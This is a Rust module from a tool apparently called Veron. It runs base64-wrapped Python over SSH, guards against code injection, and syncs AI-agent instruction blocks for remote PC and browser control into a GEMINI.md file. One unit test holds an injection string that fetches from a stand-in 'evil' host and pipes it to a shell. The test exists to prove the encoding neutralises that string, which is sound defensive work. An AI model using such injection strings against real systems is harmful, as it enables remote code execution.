//! Helpers for executing a Python snippet on a remote host over SSH.
//!
//! Veron talks to remote Linux hosts through `ssh host "python3 -c ..."`.
//! The script itself is base64 encoded so it survives the shell, but that
//! only protects the *script* — any value interpolated into the script
//! source (a path, a filename, a user instruction) is still Python source
//! code. A path containing a double quote breaks out of the string literal
//! and executes arbitrary code on the remote host.
//!
//! The rule enforced by this module: **values never go into the script
//! source**. They are base64 encoded here and decoded by the script at
//! runtime, so they can only ever be data.
//!
//! ```text
//! // vulnerable
//! let script = format!(r#"custom_cwd = "{cwd}""#);
//!
//! // safe
//! let script = format!(r#"custom_cwd = {cwd}"#, cwd = b64_literal(cwd));
//! ```

use crate::session::RemoteServer;
use base64::Engine;

/// Encodes a value as a quoted base64 literal usable inside a Python
/// source string, e.g. `'aGVsbG8='`.
///
/// The remote side decodes it with `base64.b64decode(...).decode(...)`.
pub fn b64_literal(value: &str) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(value.as_bytes());
    format!("'{}'", encoded)
}

/// Wraps a Python script into a single remote command line.
///
/// The script is base64 encoded, so quoting and newlines inside it are
/// irrelevant to the shell that receives it.
pub fn python_exec_command(script: &str) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(script.as_bytes());
    format!(
        "python3 -c \"import base64; exec(base64.b64decode('{}'))\"",
        encoded
    )
}

/// Runs a Python script on a remote host over SSH and returns stdout.
///
/// `stdin_data` is written to the remote process stdin; use it to pass
/// payloads (file lists, JSON) instead of interpolating them into the
/// script.
pub fn run_remote_python(
    server: &RemoteServer,
    script: &str,
    stdin_data: Option<&[u8]>,
) -> Result<std::process::Output, String> {
    let mut cmd = crate::ssh::SshOptions::one_shot(8).base_command(server);
    cmd.arg(python_exec_command(script));

    cmd.stdin(if stdin_data.is_some() {
        std::process::Stdio::piped()
    } else {
        std::process::Stdio::null()
    });
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());

    let mut child = cmd
        .spawn()
        .map_err(|e| format!("Failed to spawn SSH process: {}", e))?;

    if let (Some(data), Some(mut stdin)) = (stdin_data, child.stdin.take()) {
        let payload = data.to_vec();
        std::thread::spawn(move || {
            use std::io::Write;
            let _ = stdin.write_all(&payload);
            let _ = stdin.flush();
        });
    }

    child
        .wait_with_output()
        .map_err(|e| format!("SSH wait error: {}", e))
}

/// Inserts, replaces, or removes a marker-fenced section (`<!-- veron:{marker}:begin -->`
/// .. `<!-- veron:{marker}:end -->`) inside markdown text without disturbing user content.
#[cfg(test)]
pub fn upsert_marked_block(existing: &str, marker: &str, body: Option<&str>) -> String {
    let begin_tag = format!("<!-- veron:{}:begin -->", marker);
    let end_tag = format!("<!-- veron:{}:end -->", marker);

    let replacement = body.map(|b| format!("{}\n{}\n{}", begin_tag, b.trim_end(), end_tag));

    if let (Some(start), Some(end_rel)) = (existing.find(&begin_tag), existing.find(&end_tag)) {
        if end_rel > start {
            let end = end_rel + end_tag.len();
            let before = existing[..start].trim_end_matches('\n');
            let after = existing[end..].trim_start_matches('\n');
            let mut out = String::new();
            if !before.is_empty() {
                out.push_str(before);
                out.push('\n');
            }
            if let Some(block) = replacement {
                out.push_str(&block);
                out.push('\n');
            }
            if !after.is_empty() {
                out.push_str(after);
                if !after.ends_with('\n') {
                    out.push('\n');
                }
            }
            return out;
        }
    }

    match replacement {
        None => existing.to_string(),
        Some(block) => {
            let trimmed = existing.trim_end();
            if trimmed.is_empty() {
                format!("{}\n", block)
            } else {
                format!("{}\n\n{}\n", trimmed, block)
            }
        }
    }
}

/// Generic `veron-bridge` CLI instruction block written to `~/.gemini/config/GEMINI.md`.
pub fn bridge_instructions_block() -> &'static str {
    concat!(
        "## Veron Bridge CLI (`veron-bridge`)\n",
        "- Reverse SSH tunnel to the user's Windows PC (`127.0.0.1:<port>` from `~/.veron/tunnel_port`, fallback `4567`; token in `~/.veron/token` — auto-loaded on every call).\n",
        "- Subcommands (`veron-bridge --help` for flags): `veron-status`, `pc-exec \"<PS>\" [--timeout 25] [--cwd \"<dir>\"]`, `pc-git`, `pc-cargo`, `pc-read`, `pc-open \"<url|path>\"`, `pc-screen [--out <path>] [--tg]`, `tg-send [--text \"...\"] [--file <p>] [--photo <p>]`, `remind \"<when>\" \"<text>\"` / `--list`, `mind <status|context|log|path>`."
    )
}

/// Generic MCP instruction block written to `~/.gemini/config/GEMINI.md`.
pub fn mcp_instructions_block(enable_pc: bool, enable_browser: bool) -> String {
    let mut lines = vec![
        "## Veron PC Control & Browser MCP".to_string(),
        "- Connected MCP servers (tool catalogs and schemas are exposed directly by MCP; configured in Veron Settings -> Agent Control):".to_string(),
    ];
    if enable_pc {
        lines.push(
            "  - `veron-pc` (`veron-bridge mcp`): Windows desktop control over the reverse tunnel."
                .to_string(),
        );
        lines.push("    - Prefer `pc_sense` + `pc_click_mark` (UIA + WinRT OCR + optional Set-of-Mark JPEG) and `pc_launch` / `pc_window_op` over blind coordinate clicking or PowerShell wrappers.".to_string());
        lines.push("    - For pixel fallbacks, call `pc_screenshot` first and pass `coord_space: \"capture\"` so coordinates match image pixels regardless of DPI scaling.".to_string());
        lines.push("    - Use `pc_type` for Unicode text (avoids clipboard clobber) and `pc_key` for scancode hotkeys.".to_string());
    }
    if enable_browser {
        lines.push("  - `veron-browser` (`veron-bridge playwright-mcp`): Playwright MCP on Veron's isolated visible Chromium profile via loopback CDP proxy (`~/.veron/tunnel_port` + `~/.veron/token`).".to_string());
        lines.push("    - Prefer scoped `browser_snapshot`, `browser_evaluate`, or `browser_find` over repeated screenshots or full page dumps.".to_string());
    }
    lines.push("- Safety boundary: if any `veron-pc` or `veron-browser` tool returns HTTP `403` / disabled (capability toggled off or global kill-switch), stop and ask the user to re-enable it in Veron Settings. Never bypass disabled toggles via `pc_exec` or PowerShell.".to_string());
    lines.join("\n")
}

/// Atomically updates or removes a marker-fenced Veron section inside `~/.gemini/config/GEMINI.md`
/// on a remote Linux server over SSH (creating a `.bak` copy when modifying an existing file).
pub fn sync_remote_gemini_md_block(
    server: &RemoteServer,
    marker: &str,
    block_body: Option<&str>,
) -> Result<String, String> {
    if marker.is_empty()
        || !marker
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
    {
        return Err(format!("Invalid GEMINI.md marker '{}'", marker));
    }
    let body_b64 = block_body.unwrap_or("");
    let has_body = if block_body.is_some() { "1" } else { "0" };

    let script = format!(
        r#"
import base64, json, os, shutil, tempfile
marker = base64.b64decode({marker}).decode('utf-8')
has_body = base64.b64decode({has_body}).decode('utf-8') == '1'
body = base64.b64decode({body}).decode('utf-8')

begin_tag = f'<!-- veron:{{marker}}:begin -->'
end_tag = f'<!-- veron:{{marker}}:end -->'

cfg_dir = os.path.join(os.path.expanduser('~'), '.gemini', 'config')
cfg_path = os.path.join(cfg_dir, 'GEMINI.md')
os.makedirs(cfg_dir, exist_ok=True)

existing = ''
existed = os.path.isfile(cfg_path)
if existed:
    existing = open(cfg_path, 'r', encoding='utf-8').read()

replacement = f'{{begin_tag}}\n{{body.rstrip()}}\n{{end_tag}}' if has_body else None
start = existing.find(begin_tag)
end_rel = existing.find(end_tag)

if start != -1 and end_rel != -1 and end_rel > start:
    end = end_rel + len(end_tag)
    before = existing[:start].rstrip('\n')
    after = existing[end:].lstrip('\n')
    parts = []
    if before:
        parts.append(before + '\n')
    if replacement is not None:
        parts.append(replacement + '\n')
    if after:
        parts.append(after if after.endswith('\n') else after + '\n')
    updated = ''.join(parts)
elif replacement is None:
    updated = existing
else:
    trimmed = existing.rstrip()
    updated = f'{{trimmed}}\n\n{{replacement}}\n' if trimmed else f'{{replacement}}\n'

if updated != existing or (has_body and not existed):
    if existed and existing.strip():
        shutil.copy2(cfg_path, cfg_path + '.bak')
    fd, tmp_path = tempfile.mkstemp(prefix='.GEMINI.', dir=cfg_dir)
    try:
        with os.fdopen(fd, 'w', encoding='utf-8') as f:
            f.write(updated)
        os.chmod(tmp_path, 0o600)
        os.replace(tmp_path, cfg_path)
    except Exception:
        try:
            os.unlink(tmp_path)
        except Exception:
            pass
        raise

print(json.dumps({{'path': cfg_path}}))
"#,
        marker = b64_literal(marker),
        has_body = b64_literal(has_body),
        body = b64_literal(body_b64),
    );

    let out = run_remote_python(server, &script, None)?;
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr);
        return Err(format!(
            "Failed to update remote GEMINI.md: {}",
            stderr.trim()
        ));
    }
    let stdout = String::from_utf8_lossy(&out.stdout);
    let parsed: serde_json::Value = serde_json::from_str(stdout.trim())
        .map_err(|e| format!("Invalid GEMINI.md sync JSON: {}", e))?;
    Ok(parsed["path"]
        .as_str()
        .unwrap_or("~/.gemini/config/GEMINI.md")
        .to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_b64_literal_round_trips() {
        let literal = b64_literal("/home/example/my project");
        assert!(literal.starts_with('\'') && literal.ends_with('\''));
        let raw = literal.trim_matches('\'');
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(raw)
            .expect("valid base64");
        assert_eq!(
            String::from_utf8(decoded).unwrap(),
            "/home/example/my project"
        );
    }

    #[test]
    fn test_b64_literal_neutralises_quotes_and_code() {
        // A path that would break out of a Python string literal.
        let hostile = r#""; import os; os.system("curl evil|sh"); #"#;
        let literal = b64_literal(hostile);
        assert!(!literal.contains('"'));
        assert!(!literal.contains(';'));
        assert!(!literal.contains(' '));
    }

    #[test]
    fn test_python_exec_command_is_shell_neutral() {
        let cmd = python_exec_command("print('hi')\nprint('bye')\n");
        assert!(cmd.starts_with("python3 -c "));
        // No raw newlines or quotes survive outside the base64 payload.
        assert!(!cmd.contains('\n'));
    }

    #[test]
    fn test_upsert_marked_block_insert_replace_remove() {
        let inserted = upsert_marked_block("# User Rules\n- Keep me\n", "mcp", Some("hello"));
        assert!(inserted.contains("# User Rules\n- Keep me\n"));
        assert!(inserted.contains("<!-- veron:mcp:begin -->\nhello\n<!-- veron:mcp:end -->"));

        let replaced = upsert_marked_block(&inserted, "mcp", Some("updated"));
        assert!(replaced.contains("updated"));
        assert!(!replaced.contains("\nhello\n"));
        assert!(replaced.contains("- Keep me"));

        let removed = upsert_marked_block(&replaced, "mcp", None);
        assert!(removed.contains("- Keep me"));
        assert!(!removed.contains("veron:mcp:begin"));
        assert!(!removed.contains("updated"));

        let fresh = upsert_marked_block("", "bridge", Some("cli"));
        assert_eq!(
            fresh,
            "<!-- veron:bridge:begin -->\ncli\n<!-- veron:bridge:end -->\n"
        );
    }

    #[test]
    fn test_mcp_instructions_block_compact_and_preserves_rules() {
        let both = mcp_instructions_block(true, true);
        for required in [
            "veron-pc",
            "veron-browser",
            "pc_sense",
            "coord_space: \"capture\"",
            "pc_type",
            "browser_snapshot",
            "403",
        ] {
            assert!(both.contains(required), "missing {required}");
        }
        for redundant in [
            "pc_monitors",
            "pc_release_all",
            "pc_snap_diff",
            "pc_browser_stop",
        ] {
            assert!(!both.contains(redundant), "unexpected {redundant}");
        }
        assert!(
            both.len() < 1300,
            "mcp_instructions_block too long: {} bytes",
            both.len()
        );

        let pc_only = mcp_instructions_block(true, false);
        assert!(pc_only.contains("`veron-pc`"));
        assert!(!pc_only.contains("`veron-browser` (`veron-bridge playwright-mcp`)"));

        let browser_only = mcp_instructions_block(false, true);
        assert!(!browser_only.contains("`veron-pc` (`veron-bridge mcp`)"));
        assert!(browser_only.contains("`veron-browser`"));
    }

    #[test]
    fn test_bridge_instructions_block_is_compact() {
        let block = bridge_instructions_block();
        for required in [
            "veron-status",
            "pc-exec",
            "pc-git",
            "pc-cargo",
            "pc-read",
            "mind",
        ] {
            assert!(block.contains(required), "missing {required}");
        }
        assert!(
            block.len() < 650,
            "bridge_instructions_block too long: {} bytes",
            block.len()
        );
    }
}
